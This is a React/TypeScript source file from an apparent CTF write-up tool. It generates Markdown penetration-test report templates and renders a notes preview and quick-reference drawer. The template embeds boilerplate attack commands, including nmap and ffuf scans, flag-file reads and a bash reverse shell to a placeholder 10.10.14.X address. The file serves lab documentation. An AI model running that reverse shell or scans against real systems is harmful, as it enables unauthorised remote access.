import React, { useDeferredValue, useEffect, useMemo, useState } from 'react';
import { BookOpen, Eye, Plus, Search, X } from 'lucide-react';
import { m } from 'framer-motion';
import { GlobalVariables, Machine } from '../../types';
import { useCtfStore } from '../../store/useCtfStore';
import { TACTICAL_SPRING } from '../../utils/motionTokens';
import { IMAGE_URL_SCHEME, getImage } from '../../utils/imageStore';
import { interpolateCommand } from '../../utils/helpers';
import { CptsNoteEntry } from '../../utils/obsidianManualUtils';
import { resolveMachineTargetIp } from '../../hooks/useActiveTargetIp';
import { ScrollFade } from '../common/ScrollFade';
import { ObsidianMarkdownBody } from '../cheatsheet/ObsidianMarkdownBody';

const IMAGE_ID_REGEX = /zerobox-img:\/\/([A-Za-z0-9_-]+)/g;
type ImageUrlMap = ReadonlyMap<string, string | null>;

/**
 * Resolves `zerobox-img://` ids in the Markdown to object URLs. Every URL created for an id set is
 * revoked when the set changes or the component unmounts.
 */
const useResolvedImageUrls = (content: string, profileId: string): ImageUrlMap => {
  const idsKey = useMemo(() => {
    if (!content.includes(IMAGE_URL_SCHEME)) return '';
    return Array.from(new Set(Array.from(content.matchAll(IMAGE_ID_REGEX), (m) => m[1]))).sort().join(',');
  }, [content]);
  const [urls, setUrls] = useState<ImageUrlMap>(() => new Map());

  useEffect(() => {
    if (!idsKey) {
      setUrls((prev) => (prev.size === 0 ? prev : new Map()));
      return;
    }
    let cancelled = false;
    const created: string[] = [];
    (async () => {
      const next = new Map<string, string | null>();
      for (const id of idsKey.split(',')) {
        try {
          const blob = await getImage(profileId, id);
          if (cancelled) return;
          if (blob) {
            const url = URL.createObjectURL(blob);
            created.push(url);
            next.set(id, url);
          } else {
            next.set(id, null);
          }
        } catch {
          if (cancelled) return;
          next.set(id, null);
        }
      }
      if (!cancelled) setUrls(next);
    })();
    return () => {
      cancelled = true;
      created.forEach((u) => URL.revokeObjectURL(u));
    };
  }, [idsKey, profileId]);

  return urls;
};

export function generateWriteupTemplate(m: Machine): string {
  const today = new Date().toISOString().slice(0, 10);
  const tagsList = m.tags.length > 0 ? m.tags.join(', ') : 'ctf, pentest, writeup';

  return `---
title: "${m.platform || 'CTF'} Writeup - ${m.name}"
target_ip: "${m.ip}"
platform: "${m.platform}"
os: "${m.os}"
difficulty: "${m.difficulty}"
status: "${m.status}"
user_flag: "${m.userFlag || 'FLAG{...}'}"
root_flag: "${m.rootFlag || 'FLAG{...}'}"
time_spent: "${Math.round(m.timeSpentSeconds / 60)} minutes"
tags: [${tagsList}]
date: "${today}"
author: "ZeroBox Operator"
---

# ${m.name} - Writeup & Penetration Testing Report
**Target IP:** \`${m.ip}\` | **OS:** ${m.os} | **Platform:** ${m.platform} | **Difficulty:** ${m.difficulty}

---

## 1. Executive Summary & Difficulty Breakdown
- **Initial Foothold Vector:** [Brief summary of initial vulnerability, e.g. SQL Injection / LFI / Deserialization]
- **Privilege Escalation Vector:** [Brief summary of root escalation, e.g. SUID binary / Sudo misconfiguration / ADCS]
- **Perceived Rating:** ${m.difficulty} (Official) vs ${m.perceivedDifficulty || m.difficulty} (Perceived)

---

## 2. Reconnaissance & Nmap Scan Results
### TCP All-Ports Scan
\`\`\`bash
# Fast SYN and Service Version Detection
nmap -sC -sV -Pn --min-rate 2000 -oN nmap_quick.txt ${m.ip}
\`\`\`

### Discovered Services:
| Port | Service | Version | Notes / Attack Surface |
| :--- | :--- | :--- | :--- |
| 22/tcp | ssh | OpenSSH 8.4p1 | Check banner & key auth |
| 80/tcp | http | Apache 2.4.41 | Enumerate vhosts & endpoints |

### Web Directory & Endpoint Fuzzing
\`\`\`bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://${m.ip}/FUZZ -ac
\`\`\`

---

## 3. Vulnerability Analysis & Foothold Exploitation
### Discovery:
[Detail the attack vector found during enumeration]

### Exploitation Proof-of-Concept:
\`\`\`bash
# Reverse Shell or Exploit Execution
bash -i >& /dev/tcp/10.10.14.X/4444 0>&1
\`\`\`

### User Flag Loot:
\`\`\`bash
cat /home/*/user.txt
# Flag: ${m.userFlag || 'FLAG{...}'}
\`\`\`

---

## 4. Privilege Escalation & Proof of Concept
### Internal Enumeration:
- [ ] Run LinPEAS / WinPEAS automated audit
- [ ] Check SUID / Sudo permissions (\`sudo -l\`)
\`\`\`bash
sudo -l
\`\`\`

### Root Escalation:
[Explain escalation path step by step]

### Root / System Flag:
\`\`\`bash
cat /root/root.txt
# Flag: ${m.rootFlag || 'FLAG{...}'}
\`\`\`

---

## 5. Post-Exploitation Loot & Lessons Learned
- **Key Takeaway 1:** Always inspect source comments for credential leaks.
- **Key Takeaway 2:** Validate wildcard expansions in scheduled crontabs.
- **Mitigation:** Patch vulnerable services, restrict sudoers configuration, and apply least privilege principles.
`;
}

export const DeferredMarkdownPreviewPane: React.FC<{ content: string; targetIp?: string }> = React.memo(
  ({ content, targetIp }) => {
    const deferredContent = useDeferredValue(content);
    const isStale = deferredContent !== content;

    const profileId = useCtfStore((s) => s.currentProfileId) || 'guest';
    const globalVars = useCtfStore((s) => s.globalVars);
    const soundEnabled = useCtfStore((s) => s.soundEnabled);
    const imageUrls = useResolvedImageUrls(deferredContent, profileId);

    const headings = useMemo(
      () =>
        deferredContent
          .split('\n')
          .filter((l) => l.startsWith('## '))
          .map((l) => l.replace('## ', '').trim())
          .slice(0, 6),
      [deferredContent],
    );

    const { frontmatter, bodyContent } = useMemo(() => {
      const match = /^---\r?\n([\s\S]*?)\r?\n---\r?\n?/.exec(deferredContent);
      if (!match) return { frontmatter: '', bodyContent: deferredContent };
      return { frontmatter: match[1], bodyContent: deferredContent.slice(match[0].length) };
    }, [deferredContent]);

    return (
      <div
        className={`flex flex-col rounded-xl border border-subtle bg-surface-card machined-edge-subtle overflow-hidden transition-opacity duration-150 ${isStale ? 'opacity-85' : 'opacity-100'}`}
        style={{ contain: 'content' }}
      >
        <div className="flex flex-wrap items-center justify-between gap-2 border-b border-subtle px-4 py-2.5 bg-surface-sunken text-xs">
          <span className="font-semibold text-primary flex items-center gap-2">
            <Eye className="w-4 h-4 text-accent" /> Preview
          </span>
          <div className="flex items-center gap-1.5 flex-wrap">
            {headings.length > 0 && (
              <ScrollFade tabIndex={0} role="region" aria-label="Preview outline" className="hidden min-w-0 max-w-[26rem] items-center gap-1 xl:flex">
                {headings.map((h, i) => (
                  <span key={i} className="px-1.5 py-0.5 rounded bg-surface-card border border-subtle text-[11px] text-secondary whitespace-nowrap flex-shrink-0" title={h}>
                    {h}
                  </span>
                ))}
              </ScrollFade>
            )}
            {isStale && (
              <span className="text-[11px] px-1.5 py-0.5 rounded bg-surface-card text-muted border border-subtle">
                Syncing
              </span>
            )}
          </div>
        </div>

        {/* eslint-disable-next-line jsx-a11y/no-noninteractive-tabindex -- scrollable region must be keyboard-focusable */}
        <div tabIndex={0} role="region" aria-label="Rendered markdown preview" className="flex-1 p-5 overflow-y-auto max-h-[calc(100vh-280px)] bg-surface-card">
          {frontmatter && (
            <details className="mb-4 rounded-lg border border-subtle bg-surface-sunken text-xs">
              <summary className="flex min-h-8 cursor-pointer select-none items-center gap-1.5 px-3 font-medium text-secondary hover:text-primary">
                Frontmatter ({frontmatter.split('\n').filter((l) => l.trim()).length} fields)
              </summary>
              <pre className="overflow-x-auto whitespace-pre-wrap break-all border-t border-subtle px-3 py-2 font-mono text-[11px] text-secondary">
                {frontmatter}
              </pre>
            </details>
          )}
          <ObsidianMarkdownBody
            content={bodyContent}
            imageUrls={imageUrls}
            globalVars={globalVars}
            soundEnabled={soundEnabled}
            fontSize="sm"
            targetIp={targetIp}
          />
        </div>
      </div>
    );
  },
);

export const WriteupQuickRefDrawer: React.FC<{
  search: string;
  onSearchChange: (next: string) => void;
  matchingNotes: readonly CptsNoteEntry[];
  selectedMachine: Machine | undefined;
  globalVars: GlobalVariables;
  onInsertNote: (note: CptsNoteEntry) => void;
  onClose: () => void;
}> = ({ search, onSearchChange, matchingNotes, selectedMachine, globalVars, onInsertNote, onClose }) => (
  <m.div
    key="cpts-drawer"
    initial={{ opacity: 0, y: -8 }}
    animate={{ opacity: 1, y: 0, transition: TACTICAL_SPRING }}
    exit={{ opacity: 0, y: -8, transition: { duration: 0.14, ease: 'easeOut' } }}
    className="p-4 rounded-xl border border-subtle bg-surface-elevated machined-edge-subtle space-y-3 font-sans"
  >
    <div className="flex items-center justify-between border-b border-subtle pb-2.5">
      <div className="flex items-center gap-2">
        <BookOpen className="w-4 h-4 text-muted" />
        <span className="font-semibold text-primary text-xs">Quick reference from your notes</span>
        <span className="text-xs px-2 py-0.5 rounded bg-surface-sunken text-muted border border-subtle font-mono tabular-nums">
          {matchingNotes.length} matches (max 20)
        </span>
      </div>
      <button
        aria-label="Close quick reference"
        type="button"
        onClick={onClose}
        className="p-1 max-sm:p-3 rounded text-muted hover:text-primary cursor-pointer active:scale-[0.97]"
      >
        <X className="w-4 h-4" />
      </button>
    </div>

    <div className="relative">
      <Search className="w-3.5 h-3.5 text-muted absolute left-2.5 top-1/2 -translate-y-1/2" />
      <input
        type="text"
        id="writeup-notes-search"
        name="writeup-notes-search"
        aria-label="Search your notes and commands"
        value={search}
        onChange={(e) => onSearchChange(e.target.value)}
        placeholder="Search notes and commands (kerberoast, suid, lfi, bloodhound)..."
        className="w-full bg-surface-sunken border border-strong rounded-lg pl-8 pr-3 py-1.5 text-xs text-primary placeholder:text-muted focus:outline-none focus:border-accent"
      />
    </div>

    {/* eslint-disable-next-line jsx-a11y/no-noninteractive-tabindex -- scrollable region must be keyboard-focusable */}
    <div tabIndex={0} role="region" aria-label="Matching notes" className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-3 max-h-72 overflow-y-auto pr-1">
      {matchingNotes.length === 0 ? (
        <div className="col-span-full p-4 text-center text-xs text-muted">No matching notes found.</div>
      ) : (
        matchingNotes.map((note) => (
          <div
            key={note.id}
            className="p-3 rounded-lg bg-surface-sunken border border-subtle hover:border-strong transition-colors space-y-2 flex flex-col justify-between"
          >
            <div className="space-y-1">
              <div className="flex items-center justify-between gap-1">
                <span className="font-semibold text-primary text-xs truncate" title={note.title}>
                  {note.title}
                </span>
                <span className="text-[11px] px-1.5 py-0.5 rounded bg-surface-card text-muted border border-subtle flex-shrink-0">
                  {note.difficulty}
                </span>
              </div>
              <div className="text-[11px] text-muted line-clamp-2">{note.summary || note.subCategory}</div>
            </div>
            {note.commands && note.commands.length > 0 && (
              <div className="p-1.5 rounded bg-surface-inverse border border-inverse font-mono text-[11px] text-on-inverse truncate">
                {interpolateCommand(note.commands[0], {
                  ...globalVars,
                  targetIp: resolveMachineTargetIp(selectedMachine, globalVars.targetIp),
                })}
              </div>
            )}
            <div className="flex items-center justify-between gap-2 pt-1 border-t border-subtle">
              <span className="text-[11px] text-muted truncate">{note.category}</span>
              <button
                type="button"
                onClick={() => onInsertNote(note)}
                className="flex items-center gap-1 px-2.5 py-1 max-sm:py-2.5 rounded bg-surface-card hover:bg-surface-hover border border-subtle text-secondary hover:text-primary text-xs font-medium transition-colors cursor-pointer active:scale-[0.97]"
                title="Insert this note and commands into active writeup"
              >
                <Plus className="w-3 h-3" />
                <span>Insert</span>
              </button>
            </div>
          </div>
        ))
      )}
    </div>
  </m.div>
);
